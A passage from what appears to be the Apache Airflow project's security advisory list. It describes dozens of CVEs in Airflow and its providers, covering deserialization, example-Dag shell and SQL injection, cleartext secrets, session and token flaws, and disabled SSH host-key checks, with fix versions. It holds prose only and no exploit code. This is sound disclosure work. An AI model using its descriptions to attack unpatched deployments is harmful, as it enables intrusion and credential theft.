* Zhixi "Jace" Sun, independent security researcher (finder)
* Michael Lip (theluckystrike) (finder)
* Jarek Potiuk (remediation developer)


## Reserved serialization keys in Dag run conf crash the scheduler or are rebuilt as objects in the Triggerer via deadline callbacks ## { #CVE-2026-111395 }

CVE-2026-111395 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111395) [\[CVE json\]](./CVE-2026-111395.cve.json) [\[OSV json\]](./CVE-2026-111395.osv.json)



_Last updated: 2026-11-09T09:18:31.486Z_

### Affected

* Apache Airflow from 3.2.0 before 3.4.0


### Description

Apache Airflow did not reject reserved serialization keys inside a Dag run's `conf`. A user allowed to trigger a Dag that uses a deadline alert with an asynchronous callback could pass a `conf` that, once the deadline was missed, either crashed the scheduler repeatedly or was rebuilt into objects inside the Triggerer. Users are advised to upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/74834
* https://lists.apache.org/thread.html/qb4qxr40s0q6w9b9t5mfw5qf53pg97p3


### Credits
* Jarek Potiuk (finder)
* Jarek Potiuk (remediation developer)


## Connections API: apprise connection "config" extra returned in cleartext ## { #CVE-2026-107474 }

CVE-2026-107474 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-107474) [\[CVE json\]](./CVE-2026-107474.cve.json) [\[OSV json\]](./CVE-2026-107474.osv.json)



_Last updated: 2026-11-17T14:27:42.149Z_

### Affected

* Apache Airflow from 2.4.0 before 3.0.0
* Apache Airflow before 3.4.0


### Description

The Apache Airflow connections API did not mask the apprise provider's `config` connection extra, which can embed notification-service credentials. A user with permission to read connections could retrieve it in cleartext, although Airflow 3 treats connection credentials as write-only.<br><br>Users are advised to upgrade to apache-airflow 3.4.0 or later. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/73794
* https://lists.apache.org/thread.html/m7ywzkb3wo9jm6ksgskhgbkbbtll28lx


### Credits
* JelyFishhhhhh (finder)
* Jarek Potiuk (remediation developer)


## Shell command injection in the example_dag_decorator example Dag via an IPv6 zone identifier ## { #CVE-2026-101031 }

CVE-2026-101031 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-101031) [\[CVE json\]](./CVE-2026-101031.cve.json) [\[OSV json\]](./CVE-2026-101031.osv.json)



_Last updated: 2026-11-09T09:44:37.288Z_

### Affected

* Apache Airflow from 3.0.5 before 3.4.0


### Description

The `example_dag_decorator` example Dag shipped with Apache Airflow validated an IP address fetched over HTTP with Python's `ipaddress` module and then placed it into a shell command. `ipaddress` accepts IPv6 zone identifiers containing arbitrary characters, so when example Dags are loaded (`load_examples` enabled), a user who can trigger that Dag with a custom `url` parameter could point it at a server whose response injects shell commands run on the worker. This is an incomplete fix for CVE-2025-54941; users who upgraded for CVE-2025-54941 should upgrade again. Users are advised to upgrade to apache-airflow 3.4.0 or later, or to disable example Dags (`load_examples = False`), which is recommended for production.

### References
* https://github.com/apache/airflow/pull/73787
* https://www.cve.org/CVERecord?id=CVE-2025-54941
* https://lists.apache.org/thread.html/p53zxybld58wv722c7zxk0w8d2rnkfwk


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## Incomplete redaction allowlist exposes provider-declared Connection extras via the connections API ## { #CVE-2026-101030 }

CVE-2026-101030 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-101030) [\[CVE json\]](./CVE-2026-101030.cve.json) [\[OSV json\]](./CVE-2026-101030.osv.json)



_Last updated: 2026-12-14T12:46:20.757Z_

### Affected

* Apache Airflow before 3.4.1


### Description

The Apache Airflow connections API masked secrets in Connection `extra` fields by matching field names against a fixed list, which did not cover several credential fields that providers declare as secrets (for example `kube_config`, `keytab`, `certificate`, `oauth`, `routing_key` and `write_key`). A user with permission to read connections could retrieve these credentials in cleartext through the connections API, although Airflow 3 treats connection credentials as write-only. This is a further incomplete fix for CVE-2026-25219 and CVE-2026-45192; users who upgraded for those must upgrade again. Users are advised to upgrade to apache-airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/73797
* https://github.com/apache/airflow/pull/76815
* https://www.cve.org/CVERecord?id=CVE-2026-25219
* https://www.cve.org/CVERecord?id=CVE-2026-45192
* https://lists.apache.org/thread/30qxbro94gx5nd0o2fmv6boyzghjgs7z


### Credits
* JelyFishhhhhh (finder)
* Aditay Kumar (Aditya Sunny) (finder)
* JelyFishhhhhh (remediation developer)


## HashiCorp Vault secrets backend: team-scope guard bypass via user-controlled key ## { #CVE-2026-97636 }

CVE-2026-97636 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-97636) [\[CVE json\]](./CVE-2026-97636.cve.json) [\[OSV json\]](./CVE-2026-97636.osv.json)



_Last updated: 2026-09-24T21:54:56.271Z_

### Affected

* Apache Airflow HashiCorp provider from 4.6.0 before 4.8.0


### Description

Apache Airflow HashiCorp provider: the HashiCorp Vault secrets backend's team-scope guard can be bypassed with a user-controlled key. In a multi-team deployment, a Dag author scoped to one team can supply a Variable key containing a path separator that causes the backend to resolve a secret belonging to a different team, because after the team-scoped lookup misses the backend falls back to a team-agnostic path concatenated from the unvalidated key. The Execution API Variables route accepts a path-shaped key, so this is reachable from ordinary Dag code.<br><br>Affects multi-team deployments using the HashiCorp Vault secrets backend. Single-team deployments are not affected, as there is no cross-team boundary to cross. This is the same class as CVE-2026-86465, CVE-2026-68870, CVE-2026-68871 and CVE-2026-68872 in the Akeyless, Azure Key Vault, Yandex Lockbox and Amazon secrets backends.<br><br>Users of apache-airflow-providers-hashicorp are recommended to upgrade to version 4.8.0 or later, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/70006
* https://lists.apache.org/thread/l0fogo9dh5v07vnsxnhoh3c74othkr51
* https://www.cve.org/CVERecord?id=CVE-2026-68870
* https://www.cve.org/CVERecord?id=CVE-2026-68871
* https://www.cve.org/CVERecord?id=CVE-2026-68872
* https://www.cve.org/CVERecord?id=CVE-2026-86465


### Credits
* ReturnZero (finder)
* Bas Harenslak (remediation developer)


## Keycloak auth manager: logout does not invalidate the session — JWTMiddleware mints an unrevoked replacement token ## { #CVE-2026-96806 }

CVE-2026-96806 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-96806) [\[CVE json\]](./CVE-2026-96806.cve.json) [\[OSV json\]](./CVE-2026-96806.osv.json)



_Last updated: 2026-10-16T03:46:19.700Z_

### Affected

* Apache Airflow Keycloak provider before 0.11.1


### Description

The Apache Airflow Keycloak auth manager did not end the session on logout: the logout route revoked the presented token, but `KeycloakJWTMiddleware` then issued a new, unrevoked token on the same response, so the user stayed logged in. Deployments using the Keycloak auth manager are affected: after a user logs out, anyone with later access to the same browser (for example on a shared workstation) can continue to act as that user.<br><br>Users of apache-airflow-providers-keycloak are recommended to upgrade to apache-airflow-providers-keycloak 0.11.1 or later.

### References
* https://github.com/apache/airflow/pull/73695
* https://lists.apache.org/thread/7vwjg3wn8wxkprg6csxcvs6wkh301r0t


### Credits
* JelyFishhhhhh (finder)
* Jarek Potiuk (remediation developer)


## Scheduler: next_kwargs deserialized before the dict check, so resume data still invokes constructors ## { #CVE-2026-96285 }

CVE-2026-96285 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-96285) [\[CVE json\]](./CVE-2026-96285.cve.json) [\[OSV json\]](./CVE-2026-96285.osv.json)



_Last updated: 2026-11-09T09:47:20.519Z_

### Affected

* Apache Airflow from 3.3.0 before 3.4.0


### Description

Apache Airflow 3.3.1 shipped a fix for CVE-2026-67260 that checks the scheduler's decoded `next_kwargs` value is a dictionary, but performs that check only after deserializing the whole stored payload. Deserialization reconstructs nested objects of classes permitted by the deserialization allow-list — which by default includes Airflow's own classes — and runs their constructors inside the scheduler process before the check can reject the value. A Dag author, who controls a task's `next_kwargs` through the task execution API, can therefore still trigger constructor execution in the scheduler when the `awaiting_input` timeout sweep processes the task, and in the API server when the task instance is served to a worker using an older Execution API version; no non-default configuration is required. Versions before 3.3.0 are not affected. This is an incomplete fix for CVE-2026-67260: deployments that upgraded to 3.3.1 for that issue must also upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/73576
* https://github.com/apache/airflow/pull/73577
* https://www.cve.org/CVERecord?id=CVE-2026-67260
* https://lists.apache.org/thread.html/5grvgsjw0c47q0pko8vnfy35drj4jyck


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## Async SFTP hook disables host-key verification by default ## { #CVE-2026-94135 }

CVE-2026-94135 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-94135) [\[CVE json\]](./CVE-2026-94135.cve.json) [\[OSV json\]](./CVE-2026-94135.osv.json)



_Last updated: 2026-10-16T03:46:18.843Z_

### Affected

* Apache Airflow SFTP provider before 7.0.0


### Description

The Apache Airflow SFTP provider's deferrable code paths (`SFTPTrigger`, `SFTPHookAsync`, `SFTPClientPool`) disable SSH host-key verification by default unless the connection explicitly sets `no_host_key_check` to false. Deployments that run SFTP sensors or operators in deferrable mode are affected. An attacker in a machine-in-the-middle position between the triggerer and the SFTP server can impersonate the server and capture the credentials or data exchanged.<br><br>Users of apache-airflow-providers-sftp are recommended to upgrade to apache-airflow-providers-sftp 7.0.0 or later. This is a separate defect from CVE-2026-94134 (the synchronous SSH hook default, which also affects the SFTP hook); users who applied the fix for one also need this release for the other - apache-airflow-providers-sftp 7.0.0 fixes both.

### References
* https://github.com/apache/airflow/pull/73419
* https://www.cve.org/CVERecord?id=CVE-2026-94134
* https://lists.apache.org/thread/jbzs97t9y1zd1yp5rvxzjbx90mqz82kf


### Credits
* Claude Security Scans (tool)
* Igor Stepansky, OX Security (finder)
* Jarek Potiuk (remediation developer)


## SSH hook disables host-key verification by default ## { #CVE-2026-94134 }

CVE-2026-94134 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-94134) [\[CVE json\]](./CVE-2026-94134.cve.json) [\[OSV json\]](./CVE-2026-94134.osv.json)



_Last updated: 2026-10-16T03:46:17.947Z_

### Affected

* Apache Airflow SSH provider before 7.0.0
* Apache Airflow SFTP provider before 7.0.0


### Description

The Apache Airflow SSH provider hook disables SSH host-key verification by default: unless `host_key` is configured or `no_host_key_check` is explicitly set to false, it accepts any server key. This affects SSH and SFTP connections that rely on the default. An attacker in a machine-in-the-middle position between the worker and the SSH or SFTP server can impersonate the server and capture the credentials or data a task sends.<br><br>Users of apache-airflow-providers-ssh and apache-airflow-providers-sftp are recommended to upgrade to apache-airflow-providers-ssh 7.0.0 and apache-airflow-providers-sftp 7.0.0 or later. The deferrable SFTP code paths had the same default and are covered separately by CVE-2026-94135; apache-airflow-providers-sftp 7.0.0 fixes both.

### References
* https://github.com/apache/airflow/pull/73419
* https://www.cve.org/CVERecord?id=CVE-2026-94135
* https://lists.apache.org/thread/ksr1lztvd3zr74f8xd1hzch1ssl0l3lj


### Credits
* Claude Security Scans (tool)
* Igor Stepansky, OX Security (finder)
* Jarek Potiuk (remediation developer)


## Keycloak multi-team provisioning grants every team role global audit-log read ## { #CVE-2026-92228 }

CVE-2026-92228 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-92228) [\[CVE json\]](./CVE-2026-92228.cve.json) [\[OSV json\]](./CVE-2026-92228.osv.json)



_Last updated: 2026-10-16T03:46:20.522Z_

### Affected

* Apache Airflow Keycloak provider before 0.11.1


### Description

The Apache Airflow Keycloak provider's multi-team provisioning (`_attach_team_permissions`) granted every team role global read access to audit logs. Deployments that enable multi-team mode with the Keycloak auth manager and provision teams through it are affected: any authenticated member of one team could read other teams' audit events through the UI or the event-log API.<br><br>Users of apache-airflow-providers-keycloak are recommended to upgrade to apache-airflow-providers-keycloak 0.11.1 or later.

### References
* https://github.com/apache/airflow/pull/73696
* https://lists.apache.org/thread/b8wb6bogvnpfzo9do5w6d1lb8fxl5s79


### Credits
* OpenSec Intelligence (finder)
* Jarek Potiuk (remediation developer)


## SQL injection via unvalidated Dag Params in the compute-cluster example Dag ## { #CVE-2026-86843 }

CVE-2026-86843 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86843) [\[CVE json\]](./CVE-2026-86843.cve.json) [\[OSV json\]](./CVE-2026-86843.osv.json)



_Last updated: 2026-09-29T08:57:19.134Z_

### Affected

* Apache Airflow Teradata provider before 3.7.0


### Description

The Apache Airflow Teradata provider&#x27;s compute-cluster example Dag declared every one of its Dag Params as unconstrained free text and templated them straight into the compute-cluster operators, which interpolate those values into Teradata DDL. A user who is permitted to trigger that Dag - a lower-trust role than the Dag author, and one that needs no Teradata credentials of its own - could therefore supply SQL fragments that execute under the connection the task runs as, and could additionally redirect the task at any other connection defined in the deployment, because the connection id was itself a free-text Param. Only deployments that run this example Dag, or a Dag copied from it, are affected; the provider&#x27;s operator code is unchanged. Users of apache-airflow-providers-teradata are recommended to upgrade to version 3.7.0 or later, whose example constrains the Params to validated identifiers and a closed value set and removes connection selection and free-form option strings from trigger-time input. Upgrading does not change a Dag already copied from the example; users who copied it should apply the same constraints to their copy.

### References
* https://github.com/apache/airflow/pull/72714
* https://lists.apache.org/thread/js9pmhj1j6552gpn1j8wdz579pb46t0d


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## Deserialization of task-controlled XCom values in the Scheduler during dependency evaluation ## { #CVE-2026-86829 }

CVE-2026-86829 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86829) [\[CVE json\]](./CVE-2026-86829.cve.json) [\[OSV json\]](./CVE-2026-86829.osv.json)



_Last updated: 2026-11-09T09:52:40.739Z_

### Affected

* Apache Airflow before 3.4.0


### Description

Apache Airflow's scheduler fully deserializes XCom values written by task code while evaluating task dependencies. A Dag author, who controls what a task writes to XCom, therefore controls data that is deserialized inside the scheduler process - a context the Airflow security model reserves for code installed by the Deployment Manager, above the worker-scoped execution capability a Dag author is documented to have. Deployments that treat Dag authors as less trusted than Deployment Managers are affected, and the scheduler must be evaluating a task dependency that reads a task-written XCom value. Users of apache-airflow are recommended to upgrade to version 3.4.0 or later, which restricts dependency evaluation to primitive XCom values.

### References
* https://github.com/apache/airflow/pull/72718
* https://lists.apache.org/thread.html/2qbt7qnclrlxtg3f1b685533r3mvk9hv


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## Connection-editor remote code execution on the Scheduler via Kafka connection callback configuration ## { #CVE-2026-86792 }

CVE-2026-86792 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86792) [\[CVE json\]](./CVE-2026-86792.cve.json) [\[OSV json\]](./CVE-2026-86792.osv.json)



_Last updated: 2026-09-16T14:44:26.808Z_

### Affected

* Apache Airflow Apache Kafka provider from 1.15.0 before 2.0.0


### Description

Apache Airflow Apache Kafka provider versions 1.15.0 before 2.0.0 resolve dotted-path strings found in a Kafka connection&#x27;s `extra` field into Python callables via `import_string`, with no allowlist, and hand them to the confluent-kafka client which invokes them. Deployments that have enabled the Kafka event producer — `dag_run_events_enabled` or `task_instance_events_enabled`, both disabled by default — build that client inside the scheduler process, so a user whose only privilege is editing Airflow connections gains arbitrary code execution in the control plane; the Airflow security model limits connection-configuration users to code execution on workers, not the scheduler. Deployments using Google Managed Kafka are not affected, because that code path overwrites any user-supplied `oauth_cb`; plain brokers and Amazon MSK are exposed. Users are recommended to upgrade to apache-airflow-providers-apache-kafka 2.0.0 or later, which adds an allowlist configuration option for connection-string callbacks.

### References
* https://github.com/apache/airflow/pull/72208
* https://lists.apache.org/thread/jl4gpok02313yh3rvtvj8qbo11c6zpr2?users@airflow.apache.org
* https://lists.apache.org/thread/jl4gpok02313yh3rvtvj8qbo11c6zpr2


### Credits
* Claude Security Scans (tool)
* Christos Bisias (remediation developer)


## Logout ignores a presented Authorization bearer token, leaving it revocable only by expiry ## { #CVE-2026-86473 }

CVE-2026-86473 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86473) [\[CVE json\]](./CVE-2026-86473.cve.json) [\[OSV json\]](./CVE-2026-86473.osv.json)



_Last updated: 2026-11-03T04:29:17.436Z_

### Affected

* Apache Airflow from 3.0.0 before 3.3.2


### Description

Apache Airflow: the Core API logout endpoint revokes only a session token presented as the _token cookie. When a client logs out presenting its credential as an Authorization bearer header instead, the endpoint returns its normal logout response but revokes nothing, so the token remains valid until it expires. An attacker who already holds a copy of that token keeps the victim's access after the victim has logged out and believes the session ended; the default token lifetime is 24 hours and is configurable.<br><br>Affects API clients that authenticate with a bearer token rather than the browser session cookie. The attacker must already possess a copy of a valid token; obtaining one is outside the scope of this issue, and no privileges beyond the victim's own are gained.<br><br>Users of apache-airflow are recommended to upgrade to apache-airflow version 3.3.2 or later, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/72649
* https://lists.apache.org/thread/k9z1p0q1ng8m68nlnv9d1fqzscrfm7vr


### Credits
* OpenSec Intelligence (finder)
* Jarek Potiuk (remediation developer)


## CLI argv masking misses Variable values and --conn-extra, persisting secrets in audit logs ## { #CVE-2026-86468 }

CVE-2026-86468 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86468) [\[CVE json\]](./CVE-2026-86468.cve.json) [\[OSV json\]](./CVE-2026-86468.osv.json)



_Last updated: 2026-11-17T15:11:17.007Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow before 3.4.0


### Description

Apache Airflow&#x27;s CLI records its arguments in the audit log but masks secrets by argument position, so some supported command shapes leave secrets in cleartext, for example a trailing `--description` on Variable commands, `--conn-extra`, and the inline `--password` of `airflow keycloak-auth-manager` commands. A user who can read audit events but is denied Variable and Connection access can retrieve those values through the event-log API.<br><br>Users of apache-airflow are recommended to upgrade to 3.4.0 or later. Audit-log entries written before the upgrade keep the cleartext values: purge the affected entries and rotate the secrets they contain. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/72650
* https://www.cve.org/CVERecord?id=CVE-2026-50204
* https://lists.apache.org/thread.html/yl4dlhvstlnc1qogcw3n4bx216cjsmoo


### Credits
* OpenSec Intelligence (finder)
* hothaot (finder)
* Jarek Potiuk (remediation developer)


## AWS auth manager: SAML login CSRF logs users into the attacker's account ## { #CVE-2026-86467 }

CVE-2026-86467 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86467) [\[CVE json\]](./CVE-2026-86467.cve.json) [\[OSV json\]](./CVE-2026-86467.osv.json)



_Last updated: 2026-10-20T02:37:06.110Z_

### Affected

* Apache Airflow Amazon provider before 9.38.0


### Description

Apache Airflow Amazon provider: the AWS auth manager's SAML login flow does not bind the authentication response to the browser that began it. The login handler discards the AuthnRequest ID and the callback validates the assertion without requiring a matching InResponseTo, so an unauthenticated attacker who can cause a victim to load a page can complete a SAML login in the victim's browser using the attacker's own assertion, silently logging the victim into the attacker's Airflow account. Subsequent work the victim performs lands in a session the attacker controls.<br><br>Affects deployments using the AWS auth manager with SAML authentication. The victim needs only to visit an attacker-controlled page; no Airflow account or credential is required of the attacker. This is the same login-CSRF class fixed in the Keycloak auth manager as CVE-2026-40948.<br><br>Users of apache-airflow-providers-amazon are recommended to upgrade to version 9.38.0, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/73698
* https://lists.apache.org/thread/xr9d2jyk9qpglsmromt6vjl4s9jb5qn8
* https://www.cve.org/CVERecord?id=CVE-2026-40948


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (remediation developer)


## FAB Authentik provider: id_token issuer/audience not validated ## { #CVE-2026-86466 }

CVE-2026-86466 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86466) [\[CVE json\]](./CVE-2026-86466.cve.json) [\[OSV json\]](./CVE-2026-86466.osv.json)



_Last updated: 2026-09-16T14:44:32.186Z_

### Affected

* Apache Airflow FAB provider before 3.9.0


### Description

Apache Airflow FAB provider: the Authentik OAuth path in the FAB auth manager does not validate the issuer or audience claims of the id_token it accepts. An attacker holding a token that the same Authentik identity provider minted for a different client application can present it to Airflow and be authenticated as the user it names, because the audience claim is never checked. Affects deployments using the FAB auth manager with Authentik OAuth where the same Authentik instance also serves other applications; the attacker needs a valid token for any of those other applications, not for Airflow.<br><br>CVE-2026-75156 corrected the same missing validation on the Azure AD path in this file; the Authentik path was left unchanged and is fixed here. Deployments that applied the CVE-2026-75156 fix and use Authentik must also upgrade for this one.<br><br>Users of apache-airflow-providers-fab are recommended to upgrade to version 3.9.0 or later, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/72645
* https://lists.apache.org/thread/qh7fobs16p2hgln2yblbgf8ty4dvf4y7?users@airflow.apache.org
* https://www.cve.org/CVERecord?id=CVE-2026-75156
* https://lists.apache.org/thread/qh7fobs16p2hgln2yblbgf8ty4dvf4y7


### Credits
* Ritik Chaddha & NEO by ProjectDiscovery (finder)
* Jarek Potiuk (remediation developer)


## Akeyless secrets backend: team-scope guard bypass via user-controlled key ## { #CVE-2026-86465 }

CVE-2026-86465 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86465) [\[CVE json\]](./CVE-2026-86465.cve.json) [\[OSV json\]](./CVE-2026-86465.osv.json)



_Last updated: 2026-09-16T14:44:31.052Z_

### Affected

* Apache Airflow Akeyless provider before 0.3.1


### Description

Apache Airflow Akeyless provider: the Akeyless secrets backend&#x27;s team-scope guard can be bypassed with a user-controlled key. In a multi-team deployment, a Dag author scoped to one team can supply a Variable key containing a path separator that causes the backend to resolve a secret belonging to a different team, because the lookup path is concatenated from an unvalidated key after the team-scoped lookup misses. The Execution API Variables route accepts a path-shaped key, so this is reachable from ordinary Dag code.<br><br>Affects multi-team deployments using the Akeyless secrets backend. Single-team deployments are not affected, as there is no cross-team boundary to cross. This is the same class as CVE-2026-68870, CVE-2026-68871 and CVE-2026-68872 in the Azure Key Vault, Yandex Lockbox and Amazon secrets backends.<br><br>Users of apache-airflow-providers-akeyless are recommended to upgrade to version 0.3.1 or later, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/72646
* https://lists.apache.org/thread/vczt5xgqjv8ot8fpp1vdq3rmnfm50w0g?users@airflow.apache.org
* https://www.cve.org/CVERecord?id=CVE-2026-68870
* https://www.cve.org/CVERecord?id=CVE-2026-68871
* https://www.cve.org/CVERecord?id=CVE-2026-68872
* https://lists.apache.org/thread/vczt5xgqjv8ot8fpp1vdq3rmnfm50w0g


### Credits
* ReturnZero (finder)
* Jarek Potiuk (remediation developer)


## FAB Admin password PATCH does not invalidate database-backed sessions ## { #CVE-2026-86462 }

CVE-2026-86462 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-86462) [\[CVE json\]](./CVE-2026-86462.cve.json) [\[OSV json\]](./CVE-2026-86462.osv.json)



_Last updated: 2026-09-16T14:44:29.995Z_

### Affected

* Apache Airflow FAB provider from 3.2.0 before 3.9.0


### Description

Apache Airflow FAB provider: changing a user&#x27;s password through the Admin user-edit PATCH endpoint does not invalidate that user&#x27;s existing database-backed sessions. An attacker who already holds a copy of the victim&#x27;s session cookie keeps full access as that user after the password change, so the password reset does not evict them. Affects deployments using the FAB auth manager with database-backed sessions; an administrator (or the user themselves) performing a routine password change is the trigger, and no attacker interaction with the endpoint is needed.<br><br>This is a second, independent route to the outcome addressed by CVE-2026-82311, which corrected an identifier comparison in the session-invalidation helper. That fix does not repair this endpoint, because the PATCH path never calls the helper at all. Deployments that applied the CVE-2026-82311 fix must also upgrade for this one.<br><br>Users of apache-airflow-providers-fab are recommended to upgrade to version 3.9.0 or later, which fixes the issue.

### References
* https://github.com/apache/airflow/pull/72657
* https://lists.apache.org/thread/7sr4sggfv5fhhl3qgphcq0rlhg81do1s?users@airflow.apache.org
* https://www.cve.org/CVERecord?id=CVE-2026-82311
* https://lists.apache.org/thread/7sr4sggfv5fhhl3qgphcq0rlhg81do1s


### Credits
* OpenSec Intelligence (finder)
* Jarek Potiuk (remediation developer)


## Session cookie silently overrides explicit Authorization bearer header, enabling session fixation ## { #CVE-2026-82355 }

CVE-2026-82355 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-82355) [\[CVE json\]](./CVE-2026-82355.cve.json) [\[OSV json\]](./CVE-2026-82355.osv.json)



_Last updated: 2026-11-03T04:29:16.317Z_

### Affected

* Apache Airflow from 3.3.0 before 3.3.2


### Description

When a request to the Airflow core API carries both a session cookie and an explicit `Authorization: Bearer` token, Airflow resolves the caller from the cookie and ignores the bearer token, inverting the intended precedence of bearer over cookie. The request then executes -- and is recorded in the audit log -- as the cookie's principal rather than the identity the client explicitly presented.<br><br>Only Apache Airflow 3.3.0 and 3.3.1 are affected. Earlier releases do not contain the code path that caches the cookie-derived user, and are not vulnerable.<br><br>Exploiting this requires an attacker to first place a valid session cookie of their own into the victim's browser or client: for example by cookie tossing from a sibling subdomain, through cross-site scripting in a separate application sharing a parent domain, or via a shared workstation. Deployments that host the Airflow UI on a domain shared with other applications are therefore the most exposed; a deployment on a dedicated domain with no co-hosted applications is not reachable this way. The consequence is principal confusion and misattributed audit records rather than a direct privilege escalation.<br><br>Users of 3.3.0 or 3.3.1 should upgrade to Apache Airflow 3.3.2 or later, which resolves the caller from the explicitly supplied credential whenever one is present.

### References
* https://github.com/apache/airflow/pull/72225
* https://github.com/apache/airflow/pull/72723
* https://lists.apache.org/thread/3p7zpdvv40tn01m0xk5mt2rxg88mw8w1


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## DeadlineAlert fields bypass plugin-registration gate for scheduler-side deserialization ## { #CVE-2026-82337 }

CVE-2026-82337 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-82337) [\[CVE json\]](./CVE-2026-82337.cve.json) [\[OSV json\]](./CVE-2026-82337.osv.json)



_Last updated: 2026-11-09T09:51:29.653Z_

### Affected

* Apache Airflow before 3.4.0


### Description

Apache Airflow rebuilt deadline alert fields through generic deserialization, which imports and instantiates the class named in the serialized Dag, in the scheduler and API server. A Dag author could cause classes within Airflow's deserialization allow list to be constructed in those processes with arguments they control. Deployments whose Dags use deadline alerts are affected.<br><br>This is an incomplete fix of CVE-2026-45360, which only hardened the `reference` field; deployments that applied that fix remain affected through the `callback` and `interval` fields.<br><br>Users of apache-airflow are recommended to upgrade to 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/72651
* https://github.com/apache/airflow/pull/74830
* https://www.cve.org/CVERecord?id=CVE-2026-45360
* https://lists.apache.org/thread.html/9v8f3hlm6pxbwl2jt1c2bw84s80gg6kp


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## FAB password reset never invalidates sessions: string/int _user_id comparison is always false ## { #CVE-2026-82311 }

CVE-2026-82311 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-82311) [\[CVE json\]](./CVE-2026-82311.cve.json) [\[OSV json\]](./CVE-2026-82311.osv.json)



_Last updated: 2026-09-16T14:44:28.944Z_

### Affected

* Apache Airflow FAB provider from 2.4.2 before 3.9.0


### Description

Apache Airflow FAB provider: resetting a user&#x27;s password does not delete that user&#x27;s existing database-backed sessions, despite documented behaviour that it does. The cleanup compares the string identifier Flask-Login stores in the session against the user&#x27;s integer database identifier, so the comparison never matches and no session is removed. An attacker who already holds a copy of the victim&#x27;s session cookie keeps access as that user after the password change, so the reset does not evict them.<br><br>Affects deployments using the FAB auth manager with `[fab] session_backend=database`. The trigger is an administrator (or the user) running the supported password-reset command as a containment action after a session cookie has been compromised; the secure-cookie backend is out of scope, as it documents that it cannot centrally delete sessions.<br><br>apache-airflow-providers-fab 3.9.0 also fixes CVE-2026-86462, a second, independent route to the same outcome via the Admin user-edit endpoint; a single upgrade closes both.<br><br>Users of apache-airflow-providers-fab are recommended to upgrade to version 3.9.0 or later, which compares the identifiers consistently.

### References
* https://github.com/apache/airflow/pull/72198
* https://lists.apache.org/thread/mmplwl93shy615shkpp9p4fzyjvr4yqw?users@airflow.apache.org
* https://www.cve.org/CVERecord?id=CVE-2026-86462
* https://lists.apache.org/thread/mmplwl93shy615shkpp9p4fzyjvr4yqw


### Credits
* Mayank Jangid (OpenSec) (finder)
* Jarek Potiuk (remediation developer)


## FAB auth manager: deactivated users retain and renew Core API JWT access ## { #CVE-2026-82310 }

CVE-2026-82310 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-82310) [\[CVE json\]](./CVE-2026-82310.cve.json) [\[OSV json\]](./CVE-2026-82310.osv.json)



_Last updated: 2026-09-16T14:44:27.846Z_

### Affected

* Apache Airflow FAB provider from 2.0.0 before 3.9.0


### Description

Apache Airflow FAB provider: deactivating a user account does not stop tokens issued to that account before deactivation. Password authentication correctly rejects the disabled account, but the Core API continues to accept an existing, unexpired token naming it, and lets that token mint a replacement — so the account keeps its role-scoped access indefinitely after an administrator has disabled it. The user replays their own legitimate credential; no signature forgery or privilege escalation is involved, and the access stays within the roles the account already held.<br><br>Affects deployments using Airflow 3 with the FAB auth manager and Core API token authentication, where an administrator deactivates an account whose row remains in the database and whose previously issued token has not expired. The trigger is administrative deactivation as a containment action, which silently fails to contain.<br><br>Users of apache-airflow-providers-fab are recommended to upgrade to version 3.9.0 or later, which rejects tokens naming a deactivated account.

### References
* https://github.com/apache/airflow/pull/72199
* https://lists.apache.org/thread/85h9r50bmy8vgkgr5nyddryj1p5pxxy2?users@airflow.apache.org
* https://lists.apache.org/thread/85h9r50bmy8vgkgr5nyddryj1p5pxxy2


### Credits
* Mayank Jangid (OpenSec) (finder)
* Jarek Potiuk (remediation developer)


## Unvalidated account field redirects SQL API bearer token off-domain ## { #CVE-2026-81930 }

